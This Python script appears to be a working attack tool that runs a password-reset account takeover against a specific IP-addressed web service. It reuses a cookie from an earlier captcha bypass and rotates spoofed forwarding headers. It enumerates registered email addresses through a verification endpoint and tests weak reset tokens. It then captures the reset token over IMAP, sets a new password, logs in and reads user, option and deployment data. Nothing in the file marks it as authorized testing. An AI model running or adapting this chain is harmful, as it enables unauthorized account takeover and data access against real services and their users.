#!/usr/bin/env python3
# i95181: in the SAME WARP runner/exit as the turnstile solve, run the email-reset takeover chain.
import json, os, re, time, sys, imaplib, email, random, ssl, traceback

TARGET = os.environ.get("TARGET", "http://135.148.204.37").rstrip("/")
PROXY = os.environ.get("PROXY", "") or None
IMAP_USER = os.environ.get("IMAP_USER", "")
IMAP_PASS = os.environ.get("IMAP_PASS", "")
IMAP_HOST = os.environ.get("IMAP_HOST", "imap.163.com")
IMAP_PORT = int(os.environ.get("IMAP_PORT", "993"))

RES = {"target": TARGET, "proxy": PROXY, "ts": time.strftime("%F %T"), "steps": {}}

def save():
    try:
        json.dump(RES, open("chain_result.json", "w"), indent=1, ensure_ascii=False)
    except Exception as e:
        print("save err", e, flush=True)

def log(*a):
    print("[chain]", *a, flush=True)

def rand_ip():
    return "%d.%d.%d.%d" % (random.randint(1, 223), random.randint(0, 255),
                            random.randint(0, 255), random.randint(1, 254))

import httpx
COOKIE = None

def headers(extra=None):
    h = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36",
         "Accept": "application/json",
         "X-Forwarded-For": rand_ip(), "X-Real-IP": rand_ip()}
    if COOKIE:
        h["Cookie"] = "session=" + COOKIE
    if extra:
        h.update(extra)
    return h

def req(method, path, **kw):
    try:
        r = CLIENT.request(method, TARGET + path, headers=headers(kw.pop("headers", None)),
                           timeout=45, **kw)
        return {"status": r.status_code, "body": r.text[:4000],
                "set_cookie": (r.headers.get("set-cookie") or "")[:800]}
    except Exception as e:
        return {"err": repr(e)[:300]}

def load_cookie():
    global COOKIE
    try:
        d = json.load(open("results_probe37.json"))
    except Exception as e:
        log("no results_probe37.json", e)
        return None
    for a in d.get("attempts", []):
        by = a.get("bypass") or {}
        for key in ("cookies_after_step2", "cookies_after_step1"):
            ck = by.get(key) or {}
            if ck.get("session"):
                COOKIE = ck["session"]
                RES["steps"]["cookie_source"] = {"attempt": a.get("target"), "key": key,
                                                 "len": len(COOKIE)}
                log("COOKIE loaded from", a.get("target"), key, "len", len(COOKIE))
                return COOKIE
    log("no cookie in results")
    return None

def imap_connect():
    m = imaplib.IMAP4_SSL(IMAP_HOST, IMAP_PORT, timeout=45)
    m.login(IMAP_USER, IMAP_PASS)
    try:
        # NetEase requires ID command after login
        imaplib.Commands.setdefault('ID', ('NONAUTH', 'AUTH', 'SELECTED'))
        m._simple_command('ID', '("name" "probe" "version" "1.0" "vendor" "probe")')
    except Exception as e:
        log("imap ID err", e)
    return m

def imap_folders(m):
    out = []
    try:
        typ, data = m.list()
        for line in data or []:
            s = line.decode("utf-8", "replace") if isinstance(line, bytes) else str(line)
            mm = re.search(r'"([^"]*)"$', s) or re.search(r'(\S+)$', s)
            if mm:
                name = mm.group(1)
                if name:
                    out.append(name)
    except Exception as e:
        log("imap list err", e)
    if "INBOX" not in out:
        out.insert(0, "INBOX")
    return out

def imap_baseline():
    base = {"folders": {}, "ok": False}
    try:
        m = imap_connect()
        base["ok"] = True
        base["folders_list"] = imap_folders(m)
        for f in base["folders_list"]:
            try:
                typ, d = m.select('"%s"' % f, readonly=True)
                if typ != "OK":
                    continue
                typ, d2 = m.uid("search", None, "ALL")
                uids = [int(x) for x in (d2[0].split() if d2 and d2[0] else []) if x.isdigit()]
                base["folders"][f] = max(uids) if uids else 0
            except Exception as e:
                base["folders"][f] = -1
        try:
            m.logout()
        except Exception:
            pass
    except Exception as e:
        base["err"] = repr(e)[:300]
        log("imap baseline err", e)
    return base

def extract_tokens(text):
    toks = set()
    for mm in re.finditer(r"[0-9a-fA-F]{32}", text or ""):
        toks.add(mm.group(0).lower())
    return list(toks)

def imap_poll(base, deadline_s=420, interval=15):
    got = []
    if not base.get("ok"):
        return got
    t0 = time.time()
    while time.time() - t0 < deadline_s:
        try:
            m = imap_connect()
        except Exception as e:
            log("imap reconnect err", e)
            time.sleep(interval)
            continue
        try:
            for f in base.get("folders", {}):
                bu = base["folders"].get(f, 0)
                if bu is None or bu < 0:
                    continue
                try:
                    typ, d = m.select('"%s"' % f, readonly=True)
                    if typ != "OK":
                        continue
                    typ, d2 = m.uid("search", None, "UID", "%d:*" % (bu + 1))
                    uids = [int(x) for x in (d2[0].split() if d2 and d2[0] else []) if x.isdigit()]
                    uids = [u for u in uids if u > bu]
                    for u in uids[:10]:
                        typ, d3 = m.uid("fetch", str(u), "(RFC822)")
                        if typ != "OK":
                            continue
                        raw = b""
                        for part in d3 or []:
                            if isinstance(part, tuple) and len(part) >= 2:
                                raw += part[1]
                        if not raw:
                            continue
                        msg = email.message_from_bytes(raw)
                        subj = msg.get("Subject", "")
                        try:
                            subj = str(email.header.make_header(email.header.decode_header(subj)))
                        except Exception:
                            pass
                        body = ""
                        if msg.is_multipart():
                            for p in msg.walk():
                                if p.get_content_type() in ("text/plain", "text/html"):
                                    try:
                                        body += p.get_payload(decode=True).decode("utf-8", "replace")
                                    except Exception:
                                        pass
                        else:
                            try:
                                body = msg.get_payload(decode=True).decode("utf-8", "replace")
                            except Exception:
                                pass
                        toks = extract_tokens(body) + extract_tokens(subj)
                        rec = {"folder": f, "uid": u, "subject": subj[:200],
                               "from": msg.get("From", "")[:200], "date": msg.get("Date", "")[:100],
                               "tokens": toks[:20], "body_head": body[:500]}
                        log("IMAP NEW MAIL", json.dumps(rec, ensure_ascii=False)[:800])
                        got.append(rec)
                except Exception as e:
                    log("poll folder err", f, e)
        finally:
            try:
                m.logout()
            except Exception:
                pass
        if got:
            return got
        time.sleep(interval)
    return got

def main():
    global CLIENT
    CLIENT = httpx.Client(proxy=PROXY, timeout=45, verify=False, follow_redirects=True)
    RES["steps"]["status_before"] = req("GET", "/api/status")
    RES["steps"]["status_before"] = {k: (v[:300] if isinstance(v, str) else v) for k, v in RES["steps"]["status_before"].items()}
    load_cookie()
    save()

    # 0) sanity: with the fresh cookie, login with a nonexistent user => should reach cred check
    RES["steps"]["sanity_login"] = req("POST", "/api/user/login", json={"username": "zzz_nonexistent_9f3a2b", "password": "whatever"})
    log("SANITY", json.dumps(RES["steps"]["sanity_login"], ensure_ascii=False)[:600])
    save()

    # 1) email existence oracle via /api/verification
    emails = ["yibuapi@163.com",
              "admin@yibuapi.com", "haochi@yibuapi.com", "yangxiaokai@yibuapi.com",
              "root@yibuapi.com", "yibuapi@yibuapi.com", "support@yibuapi.com",
              "admin@haochi.com", "haochi@163.com", "yibuapi@126.com",
              "zz_nonexistent_%d@example.com" % random.randint(1000, 9999)]
    ver = {}
    for em in emails:
        r = req("GET", "/api/verification", params={"email": em})
        if r.get("status") in (404, 405) or "Invalid parameters" in (r.get("body") or ""):
            r2 = req("POST", "/api/verification", json={"email": em})
            r["post_fallback"] = r2
        ver[em] = r
        log("VERIFY", em, json.dumps(r, ensure_ascii=False)[:500])
        time.sleep(1.5)
    RES["steps"]["verification"] = ver
    save()

    # decide registered
    def registered(r):
        b = (r.get("body") or "")
        return ("email_already_taken" in b) or ("already" in b.lower() and "taken" in b.lower())

    reg = [e for e, r in ver.items() if registered(r)]
    RES["steps"]["registered_emails"] = reg
    log("REGISTERED", reg)

    # 2) weak validation on /api/user/reset (no turnstile) - before consuming a real token
    weak = {}
    weak["empty_token"] = req("POST", "/api/user/reset", json={"email": "yibuapi@163.com", "token": ""})
    time.sleep(31)
    weak["zero_token"] = req("POST", "/api/user/reset", json={"email": "yibuapi@163.com", "token": "0" * 32})
    RES["steps"]["reset_weak"] = weak
    log("WEAK", json.dumps(weak, ensure_ascii=False)[:800])
    save()

    target_email = "yibuapi@163.com" if "yibuapi@163.com" in reg else (reg[0] if reg else None)
    RES["steps"]["target_email"] = target_email
    if not target_email:
        RES["steps"]["final"] = "no controllable/registered email"
        save()
        return

    # only proceed if the registered email is one we can read (163)
    if target_email != "yibuapi@163.com":
        RES["steps"]["final"] = "registered email exists but mailbox not controlled: " + target_email
        save()
        return

    # baseline IMAP then trigger reset mail
    base = imap_baseline()
    RES["steps"]["imap_baseline"] = base
    log("IMAP BASELINE", json.dumps(base, ensure_ascii=False)[:800])
    save()

    send = req("GET", "/api/reset_password", params={"email": target_email})
    RES["steps"]["reset_password_send"] = send
    log("SEND", json.dumps(send, ensure_ascii=False)[:900])
    save()

    mails = imap_poll(base, deadline_s=420, interval=15)
    RES["steps"]["new_mails"] = mails
    save()
    tokens = []
    for m in mails:
        for t in m.get("tokens", []):
            if t not in tokens:
                tokens.append(t)
    RES["steps"]["tokens"] = tokens
    log("TOKENS", tokens)
    save()
    if not tokens:
        RES["steps"]["final"] = "reset email/token not received (SMTP may not send)"
        save()
        return

    # try tokens until reset succeeds
    for t in tokens[:5]:
        r = req("POST", "/api/user/reset", json={"email": target_email, "token": t})
        RES["steps"]["user_reset"] = {"token": t, "resp": r}
        log("USER_RESET", json.dumps(r, ensure_ascii=False)[:900])
        save()
        b = r.get("body") or ""
        if '"success":true' in b.replace(" ", "") or '"data"' in b:
            # extract new password candidates from data
            pw = None
            try:
                j = json.loads(b)
                d = j.get("data")
                if isinstance(d, str):
                    pw = d
                elif isinstance(d, dict):
                    pw = d.get("password") or d.get("new_password") or d.get("data")
                elif isinstance(d, list) and d:
                    pw = d[0]
                if not pw:
                    mm = re.search(r'"data"\s*:\s*"([^"]+)"', b)
                    if mm:
                        pw = mm.group(1)
            except Exception:
                mm = re.search(r'"data"\s*:\s*"([^"]+)"', b)
                if mm:
                    pw = mm.group(1)
            if pw:
                RES["steps"]["new_password"] = pw
                # 5) login with new password (try email then local-part)
                for uname in (target_email, target_email.split("@")[0]):
                    lg = req("POST", "/api/user/login", json={"username": uname, "password": pw})
                    RES["steps"].setdefault("logins", []).append({"username": uname, "resp": lg})
                    log("LOGIN", uname, json.dumps(lg, ensure_ascii=False)[:600])
                    sc = lg.get("set_cookie") or ""
                    mm = re.search(r"session=([^;,\s]+)", sc)
                    if mm:
                        COOKIE = mm.group(1)
                        RES["steps"]["authed_cookie"] = {"username": uname, "len": len(COOKIE)}
                        # /api/user/self
                        RES["steps"]["self"] = req("GET", "/api/user/self")
                        log("SELF", json.dumps(RES["steps"]["self"], ensure_ascii=False)[:900])
                        # /api/option
                        RES["steps"]["option"] = req("GET", "/api/option")
                        log("OPTION", json.dumps(RES["steps"]["option"], ensure_ascii=False)[:1200])
                        # /api/deployments (read only; may not exist)
                        RES["steps"]["deployments"] = req("GET", "/api/deployments")
                        log("DEPLOY", json.dumps(RES["steps"]["deployments"], ensure_ascii=False)[:800])
                        break
                    time.sleep(1)
                save()
                break
        time.sleep(2)
    save()
    log("DONE")

if __name__ == "__main__":
    try:
        main()
    except Exception:
        RES["fatal"] = traceback.format_exc()[:3000]
        save()
        raise
